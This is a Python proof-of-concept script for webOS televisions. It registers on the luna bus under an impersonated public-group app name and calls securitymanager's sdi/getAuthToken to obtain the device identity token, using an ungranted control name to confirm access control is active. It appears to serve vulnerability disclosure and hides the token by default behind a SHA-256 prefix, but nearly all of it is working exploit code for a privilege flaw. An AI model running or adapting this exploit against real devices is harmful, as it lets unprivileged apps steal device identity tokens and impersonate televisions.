#!/usr/bin/env python3
"""securitymanager sdi/getAuthToken gives the device identity token to any public-group caller.

Run this on the television with /usr/bin/python3.10, as any user. If you run
it as root, each call comes from a forked child that first drops to
--uid/--gid (default 505, the uid of the web application runtime), so no
call has root privileges.

The script registers on the luna bus under two service names and sends the
same empty request, luna://com.webos.service.sm/sdi/getAuthToken {}, from each:

  control   a name that no permission file grants. The hub must refuse it
            ("Denied method call"). This shows that the hub applies access
            control to this caller.
  app       a name that a shipped client-permissions file grants only the
            compat "public" group (default: the com.webos.app.livedcsjp-*
            pattern).

PASS means: the control is refused, the app name receives returnValue true
and an authToken, and a second call returns the same token. The token is
printed as its length and a SHA-256 prefix. Use --show-token to print it.

No parameter, credential, user action or network access is necessary.
"""

import argparse
import hashlib
import json
import random
import re
import sys

SDI_URI = "luna://com.webos.service.sm/sdi/getAuthToken"

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. Run the script with /usr/bin/python3.10: the hub finds
# the role of the caller from /proc/<pid>/exe, and the shipped role of that
# interpreter is "type": "regular". The hub thus applies the normal
# access-control groups to each call.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=8):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it touches the bus. This clears all capabilities, so the
    child has the privileges of an ordinary app process. The result records
    the uid and CapEff of the child, so the output shows the drop.
    """
    import json
    import os

    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def one_call(uid, gid, name, uri, payload, timeout=8):
    """Register as name in a dropped child, send one call, return the reply."""
    return run_as(uid, gid, lambda: Bus(name).call(uri, payload, timeout))


def is_denied(reply):
    """Only the hub writes this text. Any other reply came from the service."""
    return HUB_DENIAL in (reply or "")


def compact(text):
    return "".join((text or "").split())


def summary(token):
    return "len=%d sha256=%s" % (len(token), hashlib.sha256(token.encode()).hexdigest()[:16])


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.livedcsjp-poc" + nonce,
                    help="service name with only the compat public group "
                         "(default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the calls when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the calls when run as root (default 505)")
    ap.add_argument("--show-token", action="store_true",
                    help="print the full token")
    args = ap.parse_args()

    def show(label, res):
        reply = res.get("result")
        text = reply
        if reply and "authToken" in reply and not args.show_token:
            try:
                tok = json.loads(reply)["authToken"]
            except (ValueError, KeyError):
                tok = None
            if tok:
                # the raw reply escapes "/" as "\/", so replace the JSON value, not the text
                text = re.sub(r'("authToken"\s*:\s*")(?:[^"\\]|\\.)*(")',
                              lambda m: m.group(1) + "<" + summary(tok) + ">" + m.group(2), reply)
        print("%-8s uid=%s CapEff=%s name=%s" % (label, res.get("uid"), res.get("capeff"),
                                                 args.name if label != "control" else args.control_name))
        print("         reply: %s" % (text if "result" in res else res.get("error")))
        return reply

    ctl = show("control", one_call(args.uid, args.gid, args.control_name, SDI_URI, "{}"))
    first = show("app", one_call(args.uid, args.gid, args.name, SDI_URI, "{}"))
    second = show("app", one_call(args.uid, args.gid, args.name, SDI_URI, "{}"))

    def token(reply):
        try:
            data = json.loads(reply or "")
        except ValueError:
            return None
        return data.get("authToken") if data.get("returnValue") is True else None

    t1, t2 = token(first), token(second)
    if not is_denied(ctl):
        print("INCONCLUSIVE: the control name was not refused by the hub, so the "
              "result says nothing about access control.")
        return 2
    if t1 and t1 == t2:
        print("PASS: a public-group caller received the device identity token (%s), "
              "stable across calls; the ungranted control was refused." % summary(t1))
        return 0
    print("FAIL: no stable authToken for the public-group caller.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
